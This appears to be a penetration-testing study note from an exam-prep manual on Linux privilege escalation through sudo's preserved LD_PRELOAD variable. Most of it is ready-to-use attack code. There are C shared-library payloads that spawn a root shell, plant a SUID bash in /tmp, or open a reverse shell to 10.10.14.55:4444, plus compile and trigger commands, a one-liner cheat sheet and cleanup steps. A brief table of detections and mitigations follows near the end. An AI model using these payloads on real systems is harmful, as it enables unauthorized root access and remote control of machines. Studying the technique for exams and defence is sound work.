# Shared Libraries (LD_PRELOAD) — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** `sudo -l` reveals `env_keep+=LD_PRELOAD` and the user has permission to run at least one command as root (even a seemingly harmless one).
>
> **FLOW:** ENUMERATE SUDO → VERIFY COMPILER → CRAFT MALICIOUS `.SO` → EXECUTE VIA SUDO → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `sudo -l` → `which gcc` → `ldd <allowed_command>`
>
> **GOAL:** Hijack the execution of an allowed sudo command to spawn a root shell by injecting a malicious shared library before the target binary loads.

---

## 🎯 OBJECTIVE

Exploit the `LD_PRELOAD` environment variable when it is preserved by `sudo`. By compiling a malicious shared library containing an `_init()` function, an attacker can force the system to execute arbitrary code (such as spawning a shell or creating a SUID binary) *before* the allowed sudo command even runs. This effectively bypasses command restrictions, turning even safe commands (like `apache2 restart` or `ls`) into immediate root access vectors.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Check sudo configuration for LD_PRELOAD preservation
sudo -l 2>/dev/null | grep -i "LD_PRELOAD"

# Verify compiler availability
which gcc g++ 2>/dev/null

# Quick test of LD_PRELOAD functionality
echo 'void _init(){system("echo LD_PRELOAD works");}' > test.c
gcc -fPIC -shared -o test.so test.c -nostartfiles
LD_PRELOAD=./test.so ls  # Should output "LD_PRELOAD works"
```

## Manual

### Sudo Configuration Analysis

```bash
# Full sudo privileges check
sudo -l

# Look for the specific vulnerable configuration:
# Defaults env_keep+="LD_PRELOAD"
# (root) NOPASSWD: /usr/sbin/apache2
```

### Library Dependency Analysis

```bash
# View shared library dependencies of the allowed command
ldd /usr/sbin/apache2
ldd /bin/ls
```

> [!CHECK]  
> **Prerequisites for Success:**
> 1. `env_keep+=LD_PRELOAD` is present in `sudo -l` output.
> 2. You have `sudo` rights to execute *at least one* command (the command itself does not need to be exploitable).
> 3. A C compiler (`gcc`) is available on the target system.
> 4. You have write permissions in a directory (e.g., `/tmp`) to compile and store the `.so` file.

---

# 🧭 02 — DECISION TREE

```text
                     SUDO -L EXECUTED
                          │
                          ▼
                 Does output contain 
                 "env_keep+=LD_PRELOAD"?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Is GCC available?   Move to other 
                    │           vectors (SUID, 
                   YES          Cron, etc.)
                    │
                    ▼
              Craft malicious 
              shared library (.so)
                    │
                    ▼
              Execute allowed sudo 
              command with LD_PRELOAD
                    │
                    ▼
                  ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Direct Root Shell

> [!WHEN]  
> You have `LD_PRELOAD` kept in `sudo` and `gcc` is available. This is the most direct and common method.

### CRAFT PAYLOAD

```bash
# 1. Create the malicious C code
cat > /tmp/root.c << 'EOF'
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
EOF

# 2. Compile as a shared library
gcc -fPIC -shared -o /tmp/root.so /tmp/root.c -nostartfiles

# 3. Verify compilation
file /tmp/root.so
# Expected: ELF 64-bit LSB shared object
```

### EXECUTE

```bash
# Use LD_PRELOAD with ANY allowed sudo command
sudo LD_PRELOAD=/tmp/root.so /usr/sbin/apache2 restart
# OR
sudo LD_PRELOAD=/tmp/root.so /bin/ls
```

### VERIFY

```bash
id
whoami
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `uid=0(root) gid=0(root) groups=0(root)`

---

## Attack Vector 2 — Reverse Shell Payload

> [!WHEN]  
> Direct shell spawning is blocked or unstable, and you need to establish a callback to your attacker machine.

### CRAFT PAYLOAD

```bash
cat > /tmp/revshell.c << 'EOF'
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    system("bash -c 'bash -i >& /dev/tcp/10.10.14.55/4444 0>&1'");
}
EOF

gcc -fPIC -shared -o /tmp/revshell.so /tmp/revshell.c -nostartfiles
```

### EXECUTE

```bash
# 1. Start listener on attacker machine
nc -nlvp 4444

# 2. Trigger the payload
sudo LD_PRELOAD=/tmp/revshell.so /allowed/sudo/command
```

---

## Attack Vector 3 — SUID Binary Creation

> [!WHEN]  
> You want to establish persistence or the `LD_PRELOAD` execution context is dropping privileges immediately after the command runs.

### CRAFT PAYLOAD

```bash
cat > /tmp/suid.c << 'EOF'
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    system("cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash");
}
EOF

gcc -fPIC -shared -o /tmp/suid.so /tmp/suid.c -nostartfiles
```

### EXECUTE & ESCALATE

```bash
# 1. Trigger the payload
sudo LD_PRELOAD=/tmp/suid.so /allowed/sudo/command

# 2. Execute the newly created SUID binary
/tmp/rootbash -p
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
id
whoami
whoami /groups
```

> [!SUCCESS]  
> Confirm that the security context actually changed to `root` (uid=0).

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove compiled libraries and source code to maintain operational security and prevent accidental re-triggering.

### Remove Artifacts

```bash
# Remove source and compiled objects
rm -f /tmp/root.c /tmp/root.so
rm -f /tmp/revshell.c /tmp/revshell.so
rm -f /tmp/suid.c /tmp/suid.so /tmp/rootbash

# Unset the variable in your current session
unset LD_PRELOAD
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LD_PRELOAD ABUSE
│
├── sudo -l shows env_keep+=LD_PRELOAD?
│      └── YES → Is gcc available?
│
├── GCC available?
│      └── YES → Write malicious _init() C code
│
├── Compile to .so?
│      └── YES → gcc -fPIC -shared -nostartfiles
│
├── Execute with sudo?
│      └── YES → sudo LD_PRELOAD=/tmp/payload.so <any_allowed_command>
│
└── Root shell obtained?
       └── YES → Verify → Delete .c and .so files
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check for LD_PRELOAD|`sudo -l \| grep -i "LD_PRELOAD"`|
|Verify compiler|`which gcc`|
|Create payload (one-liner)|`echo 'void _init(){unsetenv("LD_PRELOAD");setuid(0);system("/bin/bash");}' > root.c`|
|Compile payload|`gcc -fPIC -shared -o root.so root.c -nostartfiles`|
|Execute escalation|`sudo LD_PRELOAD=./root.so /allowed/sudo/command`|
|Test LD_PRELOAD locally|`LD_PRELOAD=./test.so ls`|
|Clean up|`rm -f root.c root.so && unset LD_PRELOAD`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|LD_PRELOAD Preservation|Audit logs showing `sudo` executions with `LD_PRELOAD` in environment|Remove `LD_PRELOAD` from `env_keep` in `/etc/sudoers`|
|Malicious `.so` Compilation|Process monitoring showing `gcc` execution by non-root users in `/tmp`|Restrict compiler access; mount `/tmp` as `noexec`|
|SUID Binary Creation|FIM alerts on new SUID files in `/tmp` or `/var/tmp`|Regular SUID audits; restrict write access to sensitive directories|
|Reverse Shell Execution|Network monitoring showing unexpected outbound connections from system binaries|Egress filtering; restrict outbound ports for service accounts|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the sudo command is dangerous."**
> 
> The vulnerability is **the preservation of the `LD_PRELOAD` environment variable by `sudo`, which allows an attacker to hijack the dynamic linker and execute arbitrary code before the permitted command even begins.**

> [!TLDR]  
> **1. Find `env_keep+=LD_PRELOAD` in `sudo -l` → 2. Verify `gcc` is present → 3. Compile malicious `.so` with `_init()` → 4. Run `sudo LD_PRELOAD=/path/to.so <allowed_command>` → 5. Verify root → 6. Clean up files.**

> [!WARNING]  
> **The allowed sudo command does not matter.** Whether it is `apache2 restart`, `find`, or even `ls`, the `LD_PRELOAD` injection occurs *before* the command's intended logic executes. The command merely acts as the trigger for the dynamic linker to load your malicious library.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

